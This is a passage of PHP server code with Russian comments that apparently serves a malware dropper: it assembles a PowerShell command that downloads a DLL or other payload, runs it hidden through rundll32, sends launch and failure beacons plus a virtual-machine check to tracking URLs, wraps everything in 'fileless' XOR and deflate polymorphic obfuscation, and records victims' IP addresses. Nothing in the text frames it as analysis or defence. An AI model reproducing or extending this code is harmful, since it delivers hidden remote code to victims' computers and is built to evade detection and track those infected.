} else {

    // .dll и прочие — через rundll32. -ErrorAction Stop чтобы catch работал.
    $psCommand =
        $psTls .
        '$ProgressPreference="SilentlyContinue";' .
        $psDownload('dll') .
        '$ErrorActionPreference="SilentlyContinue";' .
        'try{Start-Process "rundll32.exe" -ArgumentList "$p,Run" -WindowStyle Hidden -ErrorAction Stop;$__ran=1}catch{$__ran=0};';
    if ($launchOkUrl !== '' && function_exists('ps_launch_ping')) {
        $psCommand .=
            'if($__ran -eq 1){' . ps_launch_ping($launchOkUrl) . '}' .
            'else{' . ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'run')) . '};';
    }

}

if ($launchFailUrl !== '' && function_exists('ps_launch_ping')) {
    $failDl = ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'download'));
    if ($failDl !== '') {
        $psCommand = str_replace('__CFMD_FAIL_DL__', $failDl, $psCommand);
        $psCommand = str_replace(
            'if(!(Test-Path $p)){exit}',
            'if(!(Test-Path $p)){' . $failDl . 'exit}',
            $psCommand
        );
        $psCommand = str_replace(
            'if(!(Test-Path -LiteralPath $p)){exit}',
            'if(!(Test-Path -LiteralPath $p)){' . $failDl . 'exit}',
            $psCommand
        );
    }
}
$psCommand = str_replace('__CFMD_FAIL_DL__', '', $psCommand);

// .exe / .ps1 / .dll (обычные Start-Process) — beacons уже вставлены вручную
// (с реальной проверкой $__ran и разбором reason). Осталось msi / zip / rar / прочее.
if (!in_array($extension, ['exe', 'ps1', 'dll'], true)
    && $launchOkUrl !== ''
    && function_exists('ps_append_launch_beacons')
) {
    $psCommand = ps_append_launch_beacons($psCommand, $launchOkUrl, $launchFailUrl, $extension);
}

// VM track после старта — CimInstance/реестр не должны тормозить Process.Start.
// (beacon и так в конце; явно комментируем порядок)
if ($vmBeacon !== '') {
    $psCommand .= ';' . $vmBeacon;
}

// Самоудаление не нужно — скрипт не касается диска.
$psCommand .= ';exit';

// Обёртка: fileless detach через морфированный скрипт.
// ps_obfuscate_script() даёт XOR/deflate/split-vars полиморфизм — не голый base64.
$detach = ps_memory_detach($psCommand);

echo xorHex($detach, $sessionKey);
cfmd_flush_response();

if (!$isStaticPs) {
    $stampedKey = $useToken . '@' . time();
    db_retry(function () use ($stampedKey, $useToken) {
        used_ids_with_lock(static function (array $used) use ($stampedKey, $useToken) {
            $prefix = $useToken . '@';
            $cleaned = [];
            foreach ($used as $k) {
                if ($k !== $useToken && !str_starts_with($k, $prefix)) {
                    $cleaned[] = $k;
                }
            }
            $cleaned[] = $stampedKey;
            return $cleaned;
        });
    }, 'p_used_ids');
}

if ($id) {
    try {
        p_sqlite_tune($pdo_track);
        stats_insert_execute($pdo_track, $id, $clientIp);
    } catch (Throwable $e) {
        cfmd_log('p.php', 'stats_insert_execute after payload failed', $e);
    }
}